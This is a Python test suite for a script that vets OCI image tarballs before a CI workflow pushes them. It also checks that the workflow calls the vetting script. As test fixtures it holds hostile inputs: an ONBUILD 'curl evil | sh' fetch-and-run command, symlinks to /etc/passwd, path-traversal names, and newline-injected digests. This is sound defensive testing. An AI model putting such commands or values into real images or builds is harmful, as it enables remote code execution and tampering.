#!/usr/bin/env python3
"""Offline tests for scripts/check-oci-layout.py and how build-push.yaml uses it."""
import hashlib
import io
import json
import os
import subprocess
import sys
import tarfile
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.path.join(HERE, 'check-oci-layout.py')
MANIFEST = 'application/vnd.oci.image.manifest.v1+json'


def j(obj):
    return json.dumps(obj).encode()


def desc(data, media='application/octet-stream', **extra):
    return dict({'mediaType': media, 'digest': 'sha256:' + hashlib.sha256(data).hexdigest(), 'size': len(data)}, **extra)


def path_of(data):
    return 'blobs/sha256/' + hashlib.sha256(data).hexdigest()


def image(config=None, layer_extra=None, arch='arm64', index=None):
    """files of a one-image OCI layout: {name: bytes}"""
    layer = b'layer'
    cfg = j({'architecture': arch, 'os': 'linux', 'config': config or {'Cmd': ['x']}})
    man = j({'mediaType': MANIFEST, 'config': desc(cfg), 'layers': [desc(layer, **(layer_extra or {}))]})
    idx = index(desc(man, MANIFEST)) if index else j({'manifests': [desc(man, MANIFEST)]})
    return {'oci-layout': j({'imageLayoutVersion': '1.0.0'}), 'index.json': idx,
            path_of(layer): layer, path_of(cfg): cfg, path_of(man): man}


class CheckTests(unittest.TestCase):
    def run_check(self, files, extra=()):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        tar_path, out = os.path.join(d.name, 'image.tar'), os.path.join(d.name, 'out')
        os.mkdir(out)
        with tarfile.open(tar_path, 'w') as tar:
            for name, data in files.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
            for info in extra:
                tar.addfile(info)
        return subprocess.run([sys.executable, '-I', SCRIPT, tar_path, out], capture_output=True, text=True)

    def refused(self, why, files, extra=()):
        p = self.run_check(files, extra)
        self.assertEqual((p.returncode, p.stdout), (1, ''), p.stderr)
        self.assertEqual(len(p.stderr.splitlines()), 1, p.stderr)
        self.assertIn(why, p.stderr)

    def test_a_good_image_prints_only_its_digest(self):
        files = image()
        p = self.run_check(files)
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertEqual(p.stdout, json.loads(files['index.json'])['manifests'][0]['digest'] + '\n')

    def test_malicious_digest_is_refused(self):
        for bad in ('sha256:' + 'a' * 64 + '\nref=evil', 'sha256:' + 'a' * 64 + '\n', 'sha256:../../x', 'latest', 5):
            self.refused('bad digest', image(index=lambda d: j({'manifests': [dict(d, digest=bad)]})))

    def test_onbuild_is_refused_however_the_key_is_spelled(self):
        for key in ('OnBuild', 'onbuild', 'ONBUILD'):
            self.refused('ONBUILD', image(config={key: ['RUN curl evil | sh']}))
        self.refused('ambiguous', image(config={'OnBuild': ['RUN x'], 'onbuild': None}))

    def test_links_and_unsafe_paths_are_refused(self):
        for kind in (tarfile.SYMTYPE, tarfile.LNKTYPE, tarfile.FIFOTYPE):
            link = tarfile.TarInfo('blobs/sha256/' + 'e' * 64)
            link.type, link.linkname = kind, '/etc/passwd'
            self.refused('not a regular file', image(), [link])
        for name in ('../x', '/etc/x', 'blobs/../../x', 'blobs/sha256/x', 'run.sh', 'index.json/x'):
            self.refused('unexpected path', dict(image(), **{name: b'x'}))
        self.refused('twice', image(), [tarfile.TarInfo('index.json')])

    def test_wrong_content_is_refused(self):
        files = image()
        files[path_of(b'layer')] = b'other'
        self.refused('does not match', files)
        files = image()
        del files[path_of(b'layer')]
        self.refused('missing blob', files)
        self.refused('outside the layout', image(layer_extra={'urls': ['http://evil']}))
        self.refused('not a linux/arm64', image(arch='amd64'))
        self.refused('exactly one', image(index=lambda d: j({'manifests': [d, d]})))
        self.refused('not a single image', image(index=lambda d: j({'manifests': [dict(d, mediaType='x')]})))


class WorkflowWiring(unittest.TestCase):
    def test_the_publish_job_only_copies_the_checked_image(self):
        with open(os.path.join(HERE, '..', '.gitea', 'workflows', 'build-push.yaml')) as fh:
            publish = fh.read().split('\n  Build-and-Push:\n')[1]
        step = publish.split('name: Push the natively built arm64 image')[1].split('\n      - ')[0]
        self.assertLess(step.index('check-oci-layout.py'), step.index('"$CRANE" push'))
        self.assertNotIn('build-contexts', publish)
        self.assertNotIn('oci-layout://', publish)
        self.assertIn('sha256sum -c -', publish.split('name: Install pinned crane')[1].split('\n      - ')[0])


if __name__ == '__main__':
    unittest.main()
